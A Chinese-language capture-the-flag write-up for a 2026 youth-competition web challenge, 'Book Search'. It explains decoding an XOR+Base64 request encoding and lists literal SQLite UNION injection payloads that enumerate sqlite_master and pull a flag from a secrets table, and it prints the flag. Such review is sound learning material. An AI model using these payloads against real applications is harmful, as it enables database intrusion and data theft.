# 2026-jksn-quals Web-1.图书搜索——包在 XOR+Base64 里的 SQLite 注入

- 题型: web
- 题目: Web-1.图书搜索（2026 第六届极客少年挑战赛 WEB）
- 识别信号: 前端整页 canvas 渲染（防常规抓包阅读）、手工测试发现 /api/search 接口、请求体 {"q": "<XOR+Base64 编码的搜索词>"}、后端明示 sqlite
- 核心技术链: 前端定位 API 端点与编码协议（XOR 后 Base64）、单引号探测确认 UNION 注入、sqlite_master 注表名、secrets 表取 flag
- 失败原因: 被 canvas 渲染劝退（页面源码仍在、直接看 JS 或 DevTools 网络层）、没先解出编码协议就盲传 payload（注入语句要先 XOR+Base64 编码再提交）
- 可迁移模式: 自定义编码层的注入三步：①看清 q 参数编码方式（控制台复现）②构造纯文本 payload ③按同协议编码后发送；sqlite 无 information_schema，系统表是 sqlite_master(name, sql)
- 变体预测: 响应也编码返回、WAF 字符过滤绕过、二次注入
- 标签: 识别信号=canvas渲染+自定义编码API+sqlite题面；陷阱类型=被前端劝退+payload未按协议编码；可迁移模式=编码层注入三步；变体预测=响应编码/二次注入
- 结果: SOLVED（人工复盘学习，来源 mengxiblog.top geekyouth-2026-qual）
- flag: flag:9ab8ab86ef513355fa570a5766ed875d:

## 解法

步骤: ①DevTools 网络面板找到 /api/search，控制台复现 q 的 XOR+Base64 编码
步骤: ②' 探测报错确认注入点；' UNION SELECT 1,2,3,4-- 定回显位
步骤: ③' UNION SELECT 1,name,sql,4 FROM sqlite_master WHERE type='table'-- 列出 books/secrets 两表
步骤: ④' UNION SELECT 1,flag,3,4 FROM secrets-- 取 flag

## 一得

canvas 前端只是视觉干扰——网络面板里的 API 与编码协议一目了然；注入题的编码层（XOR/Base64/加密）先在控制台复现再发 payload，一通百通。
